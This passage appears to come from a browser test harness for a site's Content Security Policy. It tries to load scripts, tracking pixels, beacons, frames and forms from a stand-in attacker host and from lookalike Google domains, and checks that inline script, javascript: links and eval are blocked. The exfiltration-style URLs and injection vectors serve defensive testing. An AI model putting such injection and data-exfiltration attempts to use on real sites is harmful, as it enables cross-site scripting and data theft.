      ['script', EVIL + '/x.js', false],
      ['picture', EVIL + '/steal.gif?data=1', false],
      ['request', EVIL + '/collect', false],
      ['beacon', EVIL + '/beacon', false],
      ['frame', EVIL + '/', false],
      ['object', EVIL + '/plugin.swf', false],
      ['form sent elsewhere', EVIL + '/form', false],
      ['base address', EVIL + '/', false],
      ['script written into the page', '', false],
      ['on-click attribute', '', false],
      ['javascript: link', '', false],
      ['text turned into code (eval)', '', false],
      ['style block', '', on.ads],
      ['style attribute', '', on.ads],
      ['picture', 'data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==', on.ads],
      ['script', 'https://www.googletagmanager.com/gtag/js?id=' + GA_ID, on.analytics],
      ['script', 'https://www.googletagmanager.com/gtm.js?id=' + GTM_ID, on.analytics],
      ['request', 'https://www.google-analytics.com/g/collect?v=2', on.analytics],
      ['request', 'https://region1.google-analytics.com/g/collect?v=2', on.analytics],
      ['request', 'https://region1.analytics.google.com/g/collect?v=2', on.analytics],
      ['picture', 'https://www.google-analytics.com/collect?v=1', on.analytics],
      ['script', 'https://www.googletagmanager.com.evil.example/gtag/js', false],
      ['script', 'https://evil.example/www.googletagmanager.com/gtag/js', false],
      ['script', 'https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=' + ADS_CLIENT, on.ads],
      ['frame', 'https://googleads.g.doubleclick.net/pagead/ads?client=' + ADS_CLIENT, on.ads],
      ['frame', 'https://tpc.googlesyndication.com/safeframe/1-0-40/html/container.html', on.ads],
      ['picture', 'https://pagead2.googlesyndication.com/pagead/gen_204?id=test', on.ads],
      ['request', 'https://pagead2.googlesyndication.com/getconfig/sodar?sv=200', on.ads],
      ['frame', 'https://www.youtube.com/embed/x', false],
      ['script', 'https://cdn.jsdelivr.net/npm/x/x.js', false]
    ];

    var table = [];
    for (var i = 0; i < plan.length; i++) {
      var kind = plan[i][0];
      var target = plan[i][1];
      var letThrough = plan[i][2];
      var result = await attempt(kind, target);
      var what = kind + (target ? ' ' + (target.indexOf('data:') === 0 ? 'data: (embedded picture)' : target) : '');
      table.push((result.refused ? 'refused  ' : 'allowed  ') + what);
      if (letThrough) check('allowed, as needed: ' + what, !result.refused, result.note);
      else check('refused by the browser: ' + what, result.refused, result.ran ? 'IT RAN' : result.note);
    }
    info('policyTable', table);
    check('nothing injected during these attempts ever ran', window.__xss === undefined);
  };

  /* =====================================================================
     start
     ===================================================================== */

  function start() {
    var chosen = tests[test];
    if (!chosen) {
      check('the test "' + test + '" exists', false);
      return finish();
    }
    var result;
    try { result = chosen(); } catch (error) { result = Promise.reject(error); }
    Promise.resolve(result).then(function (value) {
      if (value !== MOVING) finish();
    }, function (error) {
      check('the test ran to its end', false, String((error && error.stack) || error));
      finish();
    });
  }

  if (doc.readyState === 'complete') setTimeout(start, 60);
  else window.addEventListener('load', function () { setTimeout(start, 60); });
})();
